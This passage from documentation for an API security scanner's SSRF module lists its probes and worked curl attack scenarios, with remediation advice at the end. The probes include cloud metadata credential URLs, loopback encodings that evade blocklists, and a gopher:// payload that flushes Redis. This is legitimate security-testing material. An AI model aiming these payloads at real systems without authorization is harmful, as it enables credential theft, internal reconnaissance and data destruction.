{"callback": "gopher://127.0.0.1:6379/_FLUSHALL%0d%0a"}   ← scheme smuggling
```

### 4. Cloud metadata probes

Five cloud-provider instance-metadata endpoints are probed with their required headers:

| Provider | URL | Required header |
|----------|-----|-----------------|
| AWS IMDSv1 | `http://169.254.169.254/latest/meta-data/iam/security-credentials/` | — |
| GCP | `http://metadata.google.internal/computeMetadata/v1/instance/` | `Metadata-Flavor: Google` |
| Azure | `http://169.254.169.254/metadata/instance?api-version=2021-02-01` | `Metadata: true` |
| DigitalOcean | `http://169.254.169.254/metadata/v1` | — |
| Oracle Cloud | `http://169.254.169.254/opc/v1/instance/` | — |

### 5. IP-encoding bypass payloads

When `bypass_encodings` is `true` (the default), seven bypass-encoded loopback variants are generated to evade naive blocklists:

| Encoding | Payload |
|----------|---------|
| Decimal | `http://2130706433/` |
| Octal | `http://0177.0.0.1/` |
| Hexadecimal | `http://0x7f000001/` |
| IPv6 short | `http://[::1]/` |
| IPv6 full | `http://[0:0:0:0:0:ffff:127.0.0.1]/` |
| Zero IP | `http://0.0.0.0/` |
| Credentials prefix | `http://user@127.0.0.1/` |

A bypass probe that matches an internal-target signature or returns a 2xx response emits `SSRF_SCHEME_BYPASS` (HIGH), not `SSRF_INTERNAL_ACCESS`, so blocklist-evasion findings are clearly distinguishable in reports.

### 6. URL scheme bypass payloads

The following dangerous URL schemes are injected as scheme-based probes:

```
file://, ftp://, gopher://, dict://, sftp://, ldap://
```

A scheme probe that returns any non-error response (status < 500) emits `SSRF_SCHEME_BYPASS` (HIGH). A scheme probe whose response body matches file-system content signatures (e.g. `/etc/passwd` markers) emits `FILE_PROTOCOL_ACCESS` (CRITICAL).

### 7. Out-of-band (blind) SSRF detection

When `--ssrf-callback-url` is set, the callback URL is injected into every query parameter, SSRF-prone header, and (when enabled) JSON body field. A 2xx response with no internal-target signature in the body triggers an `SSRF_BLIND` (CRITICAL) finding. The operator must verify the callback hit on their OOB listener independently.

### 8. Internal port scanning (aggressive)

When `--allow-aggressive-ssrf` and `--ssrf-scan-ports` are both set, the module probes each listed port via `http://127.0.0.1:{PORT}/` injected into query parameters. Open ports are detected by two signals:
- Response status outside the 4xx range (`< 400` or `>= 500`)
- Response time more than 2,000 ms faster than the median across all port probes

### 9. Redirect-chain probes (aggressive)

When `--allow-aggressive-ssrf` is set, two redirect-chain payload variants are tested per internal target:
- **Credentials-prefix**: `http://{target}@external.ssrf.test/`
- **Query-redirect**: `http://external.ssrf.test/?next=http://{target}/`

A response that matches internal-target signatures emits `SSRF_INTERNAL_ACCESS` (CRITICAL) with evidence naming the redirect-chain technique.

## 🧲 Injection Points

The SSRF module covers three injection surfaces automatically:

```
Query params ──► url, uri, target, dest, redirect, host
Headers      ──► X-Forwarded-For, Referer, X-Forwarded-Host, X-Forwarded-Proto
JSON body    ──► url, uri, target, webhook, callback, imageUrl, avatarUrl,
(opt-in)         feedUrl, importUrl, source, endpoint, api, service, host, destination

Import sources (Full Replay Mode):
  ──► All URL-like fields auto-detected from imported request body
  ──► Plus any --ssrf-body-field explicit names
  ──► All with original headers (auth/cookies) preserved
```

Every finding's `evidence` field identifies the injection point type (`query`, `header`, or `body`) and the specific parameter/header/field name used.

## 🎯 Attack Scenarios

Each scenario shows the exact `curl` equivalent of what the module sends, so you can reproduce findings manually or understand exactly what is being tested.

### Level 1 — Classic SSRF (loopback / internal network access)

The API accepts a URL for a server-side action (fetch avatar, validate link, generate PDF). No validation. The module sends this for every URL-accepting body field via `--ssrf-body-methods POST`:

```bash
# What the module sends automatically
curl -X POST https://api.victima.com/v1/fetch-avatar \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer <JWT_TOKEN>" \
  -d '{"url": "http://127.0.0.1:9000/admin/status"}'

curl -X POST https://api.victima.com/v1/fetch-avatar \
  -H "Content-Type: application/json" \
  -d '{"imageUrl": "http://192.168.1.1/index.html"}'
```

**apileaks command:**
```bash
python apileaks.py owasp ssrf \
  --target https://api.victima.com \
  --ssrf-body-methods POST \
  --ssrf-internal-targets 192.168.1.1
```

---

### Level 2 — Cloud metadata credential theft (AWS/GCP/Azure)

The five cloud metadata probes run automatically. No extra flags needed — they are part of the built-in probe set. With `--ssrf-body-methods POST` they also hit JSON body fields:

```bash
# AWS IMDSv1 — no token required on legacy configurations
curl -X POST https://api.victima.com/v2/parse-webhook \
  -H "Content-Type: application/json" \
  -d '{"endpoint": "http://169.254.169.254/latest/meta-data/iam/security-credentials/backend-api-role"}'

# GCP — module sends the required Metadata-Flavor header automatically
curl -X POST https://api.victima.com/v2/parse-webhook \
  -H "Content-Type: application/json" \
  -H "Metadata-Flavor: Google" \
  -d '{"target_url": "http://metadata.google.internal/computeMetadata/v1/instance/disks/?recursive=true"}'
```

**apileaks command:**
```bash
python apileaks.py owasp ssrf \
  --target https://api.victima.com \
  --ssrf-body-methods POST
# GCP header is injected automatically for the metadata.google.internal probe
```

**Finding emitted:** `SSRF_CLOUD_METADATA` (CRITICAL) with the matched signature (e.g. `iam/security-credentials`, `access_token`, `computeMetadata`).

---

### Level 3 — Blocklist bypass (IP encoding evasion)

Developers implement a regex blocklist for `localhost`, `127.0.0.1`, `169.254.169.254`. The module generates all seven bypass encodings automatically (controlled by `bypass_encodings: true`, the default):

```bash
# Decimal encoding — 127.0.0.1 → 2130706433
curl -X POST https://api.victima.com/v3/verify-link \
  -H "Content-Type: application/json" \
  -d '{"url": "http://2130706433:8080"}'

# Hex encoding
curl -X POST https://api.victima.com/v3/verify-link \
  -H "Content-Type: application/json" \
  -d '{"url": "http://0x7f000001/"}'

# IPv6 loopback
curl -X POST https://api.victima.com/v3/verify-link \
  -H "Content-Type: application/json" \
  -d '{"url": "http://[::1]/"}'

# Credentials-prefix confusion (parser-dependent)
curl -X POST https://api.victima.com/v3/verify-link \
  -H "Content-Type: application/json" \
  -d '{"url": "http://user@127.0.0.1/"}'
```

**apileaks command:**
```bash
python apileaks.py owasp ssrf \
  --target https://api.victima.com \
  --ssrf-body-methods POST,PUT,PATCH
# bypass_encodings is true by default — all 7 variants are generated automatically
```

**Finding emitted:** `SSRF_SCHEME_BYPASS` (HIGH) — distinguishable from plain `SSRF_INTERNAL_ACCESS` so you know the blocklist was bypassed, not absent.

---

### Level 4 — Blind SSRF (OOB callback) + protocol smuggling

The server fetches the URL but never returns the content. Combine `--ssrf-callback-url` with `--ssrf-body-methods` to cover all injection points including body fields. For protocol smuggling via `gopher://`, the built-in scheme probes handle it automatically:

```bash
# Blind SSRF — check your Interactsh/Burp Collaborator listener for incoming requests
curl -X POST https://api.victima.com/v1/fetch-avatar \
  -H "Content-Type: application/json" \
  -d '{"callback": "https://xyz.interact.sh/blind-ssrf-check"}'

# Gopher protocol smuggling to Redis (scheme probe, runs automatically)
curl -X POST https://api.victima.com/v1/fetch-avatar \
  -H "Content-Type: application/json" \
  -d '{"source_url": "gopher://127.0.0.1:6379/_FLUSHALL%0d%0aSET%20key%20value%0d%0aQUIT"}'
```

**apileaks command:**
```bash
python apileaks.py owasp ssrf \
  --target https://api.victima.com \
  --ssrf-body-methods POST,PUT,PATCH \
  --ssrf-callback-url https://xyz.interact.sh \
  --allow-aggressive-ssrf \
  --ssrf-scan-ports 6379,27017,5432,3306,8080,9200
```

**Findings emitted:**
- `SSRF_BLIND` (CRITICAL) — 2xx response to OOB callback probe with no reflected content
- `SSRF_SCHEME_BYPASS` (HIGH) — `gopher://` or `dict://` returned non-error status
- `SSRF_PORT_SCAN` (MEDIUM) — internal port responded faster than the timeout median

---

### Level 5 — Import-source Full Replay (Burp XML / HAR)

You have a Burp Suite or Caido capture of authenticated requests hitting `/api/v1/profile-picture` and `/api/v2/webhook`. Rather than guessing which fields exist and re-supplying auth tokens manually, feed the export directly:

```bash
# Burp Suite XML export
python apileaks.py owasp ssrf \
  --target https://staging-api.victima.com \
  --burp-xml ~/burp_history.xml \
  --ssrf-callback-url https://xyz.interact.sh

# What the module does internally for each imported JSON request:
# 1. Parse: method=POST, path=/api/v1/profile-picture
#           headers={Authorization: Bearer <orig_token>, Cookie: session=<orig_cookie>}
#           body={imageUrl: "https://cdn.example.com/img.jpg", name: "Alice"}
#
# 2. Auto-detect URL-like fields: ["imageUrl"]   ← name keyword match
#
# 3. For each probe payload (internal targets + bypass encodings + OOB callback):
#    POST https://staging-api.victima.com/api/v1/profile-picture
#    Authorization: Bearer <orig_token>
#    Cookie: session=<orig_cookie>
#    Content-Type: application/json
#    {"imageUrl": "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
#     "name": "Alice"}      ← non-URL field keeps original value
```

**apileaks command:**
```bash
# HAR from Caido with an extra explicit field
python apileaks.py owasp ssrf \
  --target https://staging-api.victima.com \
  --har ~/caido_traffic.har \
  --ssrf-body-field internalServiceUrl \
  --ssrf-callback-url https://xyz.interact.sh
```

**Findings emitted:** same categories as normal body injection (`SSRF_INTERNAL_ACCESS`, `SSRF_CLOUD_METADATA`, `SSRF_BLIND`, `SSRF_SCHEME_BYPASS`) — the difference is that the probes carry the correct auth context from real captured traffic, dramatically increasing the likelihood of reaching authenticated-only SSRF surfaces.

## 📊 Finding Categories

All SSRF findings map to OWASP **API7**.

| Category | Severity | When emitted |
|----------|----------|--------------|
| `SSRF_INTERNAL_ACCESS` | CRITICAL | Internal/loopback content signature matched in response body |
| `FILE_PROTOCOL_ACCESS` | CRITICAL | File-system content (e.g. `/etc/passwd`) returned via scheme probe |
| `SSRF_CLOUD_METADATA` | CRITICAL | Cloud metadata content signature matched from a cloud metadata probe |
| `SSRF_BLIND` | CRITICAL | 2xx response to callback URL injection with no reflected internal content (heuristic) |
| `SSRF_BLIND_CONFIRMED` | CRITICAL | Confirmed out-of-band interaction (DNS/HTTP) on an `--oast` collaborator subdomain |
| `XXE_OOB_CONFIRMED` | CRITICAL | `--oast-xxe`: XML external entity triggered an out-of-band fetch to the collaborator |
| `CMDI_OOB_CONFIRMED` | CRITICAL | `--oast-cmdi`: injected shell command called out to the collaborator |
| `SSTI_OOB_CONFIRMED` | CRITICAL | `--oast-ssti`: template-injection payload executed and called out to the collaborator |
| `SSRF_SCHEME_BYPASS` | HIGH | Bypass-encoded probe or scheme probe returns status < 500 |
| `SSRF_PORT_SCAN` | MEDIUM | Internal port probe: non-4xx status or response time anomaly detected |

### Example findings

**SSRF_CLOUD_METADATA — AWS credentials reachable**
```
Category:    SSRF_CLOUD_METADATA
Severity:    CRITICAL
Endpoint:    GET https://api.example.com/fetch
Injection:   query[url] = http://169.254.169.254/latest/meta-data/iam/security-credentials/
Signature:   iam/security-credentials
Evidence:    Cloud metadata content reached via query injection. Signature matched:
             'iam/security-credentials'. Status: 200.
```

**SSRF_BLIND — Potential blind SSRF via header injection**
```
Category:    SSRF_BLIND
Severity:    CRITICAL
Endpoint:    POST https://api.example.com/webhook
Injection:   header[X-Forwarded-For] = https://xyz.interact.sh
Evidence:    Potential blind SSRF — server returned 2xx without reflecting internal
             content. Check your OOB listener for an incoming request.
```

**SSRF_SCHEME_BYPASS — Bypass encoding evaded blocklist**
```
Category:    SSRF_SCHEME_BYPASS
Severity:    HIGH
Endpoint:    GET https://api.example.com/proxy
Injection:   query[url] = http://2130706433/
Evidence:    Decimal-encoded loopback (127.0.0.1) returned 2xx — blocklist bypass confirmed.
```

**SSRF_PORT_SCAN — Internal port 6379 (Redis) reachable**
```
Category:    SSRF_PORT_SCAN
Severity:    MEDIUM
Endpoint:    GET https://api.example.com/fetch
Injection:   query[url] = http://127.0.0.1:6379/
Evidence:    Internal port 6379 appears reachable. Status: 200.
             Response time: 12.3 ms. Median across probed ports: 4892.1 ms.
```

## 🔐 Safe Mode Interaction Matrix

| Probe type | `safe_mode=false` | `safe_mode=true` |
|------------|-------------------|------------------|
| Query param injection (any method) | ✅ | ✅ GET/HEAD only |
| Header injection (any method) | ✅ | ✅ GET/HEAD only |
| Body injection (POST/PUT/PATCH) | ✅ if `body_injection=true` | ❌ skipped |
| OOB callback on GET/HEAD | ✅ if `callback_url` set | ✅ if `callback_url` set |
| OOB callback on POST/PUT/PATCH body | ✅ if `callback_url` set | ❌ skipped |
| Port scan probes | ✅ if `allow_port_scan=true` | ❌ skipped |
| Redirect-chain probes | ✅ if `allow_port_scan=true` | ❌ skipped |
| Full Replay Mode — GET/HEAD from import | ✅ | ✅ |
| Full Replay Mode — POST/PUT/PATCH/DELETE from import | ✅ | ❌ skipped |

## 🛠️ Remediation

### Validate and allow-list outbound targets

The most effective defense. Instead of blocking known-bad destinations, explicitly enumerate permitted outbound hosts:

```python
# Good: strict allow-list
ALLOWED_OUTBOUND_HOSTS = {"api.trusted-partner.com", "cdn.example.com"}

def fetch_url(url: str) -> bytes:
    parsed = urllib.parse.urlparse(url)
    if parsed.hostname not in ALLOWED_OUTBOUND_HOSTS:
        raise ValueError(f"Outbound request to '{parsed.hostname}' is not permitted.")
    if parsed.scheme not in {"http", "https"}:
        raise ValueError(f"URL scheme '{parsed.scheme}' is not permitted.")
    return requests.get(url, timeout=5).content
```

### Block access to cloud instance metadata

Enforce network-layer rules that prevent any application process from reaching link-local metadata addresses:

```bash
# Linux iptables — drop outbound traffic to 169.254.169.254 from the app user
iptables -A OUTPUT -m owner --uid-owner app_user -d 169.254.169.254 -j DROP

# AWS: use IMDSv2 (token-required) to harden the metadata endpoint
aws ec2 modify-instance-metadata-options \
  --instance-id i-xxxx \
  --http-tokens required \
  --http-endpoint enabled
```

### Disable dangerous URL schemes in server-side fetchers

Restrict any library that performs server-side URL fetching to `http://` and `https://` only:

```python
# Good: restrict schemes before any request is issued
import urllib.parse

def validate_url(url: str) -> str:
    parsed = urllib.parse.urlparse(url)
    if parsed.scheme not in {"http", "https"}:
        raise ValueError(f"Scheme '{parsed.scheme}' is not allowed.")
    return url
```

### Reject loopback and RFC-1918 addresses

In addition to scheme validation, explicitly block loopback and private IP ranges at the application level and/or via an egress firewall:

```python
import ipaddress, socket

BLOCKED_RANGES = [
    ipaddress.ip_network("127.0.0.0/8"),
    ipaddress.ip_network("10.0.0.0/8"),
    ipaddress.ip_network("172.16.0.0/12"),
    ipaddress.ip_network("192.168.0.0/16"),
    ipaddress.ip_network("169.254.0.0/16"),  # link-local / metadata
    ipaddress.ip_network("::1/128"),          # IPv6 loopback
]

def is_blocked(hostname: str) -> bool:
    try:
        ip = ipaddress.ip_address(socket.gethostbyname(hostname))
    except (socket.gaierror, ValueError):
        return True  # Unresolvable or invalid — block by default
    return any(ip in network for network in BLOCKED_RANGES)
```

### Disable automatic redirect following

Many SSRF payloads rely on redirect chains. Configure server-side HTTP clients to not follow redirects automatically:

```python
# requests — disable redirect following
response = requests.get(url, allow_redirects=False, timeout=5)

# httpx — disable redirect following
async with httpx.AsyncClient(follow_redirects=False) as client:
    response = await client.get(url)
```

### Sanitize URL-accepting JSON body fields

If your API accepts URLs in body fields (e.g. `webhook`, `imageUrl`, `callback`), validate them against the same allow-list used for query-parameter inputs:

```python
class WebhookRequest(BaseModel):
    callback_url: AnyHttpUrl  # Pydantic validates scheme; add host validation separately

    @validator("callback_url")
    def validate_callback(cls, v):
        if v.host not in ALLOWED_OUTBOUND_HOSTS:
            raise ValueError("callback_url host is not in the permitted list")
        return v
```

---

## 🔧 Known Fixes & Behavior Notes

### Empty bearer token no longer causes `Illegal header value` errors

In earlier builds, running `owasp ssrf` (or any OWASP subcommand) without a `--jwt` flag would inject an empty `Authorization: Bearer ` header that caused every request to fail with an `httpx` `Illegal header value` error. This is now fixed: when the auth context carries an empty token the `Authorization` header is omitted entirely, so unauthenticated scans against open APIs work correctly.

**Before (broken):**
```bash
python apileaks.py owasp ssrf --target http://localhost:8000 --openapi /tmp/spec.json
# All requests failed: "Illegal header value b'Bearer '"
```

**After (fixed):**
```bash
python apileaks.py owasp ssrf --target http://localhost:8000 --openapi /tmp/spec.json
# Requests succeed; Authorization header is omitted when no token is supplied
```

### `--openapi` on `owasp ssrf` disables parameter fuzzing automatically

When `--openapi` or `--postman` is passed to `owasp ssrf`, the engine seeds the scan from spec operations and disables both wordlist discovery and parameter fuzzing. Without this, the parameter fuzzer would run 352 probes per endpoint (the full `parameters.txt` wordlist) before the SSRF module could start — adding several minutes of noise that produces no SSRF-relevant findings.

If you need both parameter fuzzing and SSRF testing in one run, use `scan --modules ssrf` (which supports `--openapi`) and add the `par` command separately:
```bash
# Parameter discovery first
python apileaks.py par --target https://api.example.com/v1/proxy --methods GET

# SSRF testing next (spec-scoped, no parameter fuzzing)
python apileaks.py owasp ssrf \
  --target https://api.example.com \
  --openapi /tmp/spec.json \
  --ssrf-body-methods POST
```

---

The SSRF Testing Module provides full-coverage detection of API7 vulnerabilities, from blind OOB callbacks and cloud credential exposure to blocklist-bypass encodings and internal port reachability. 🛡️
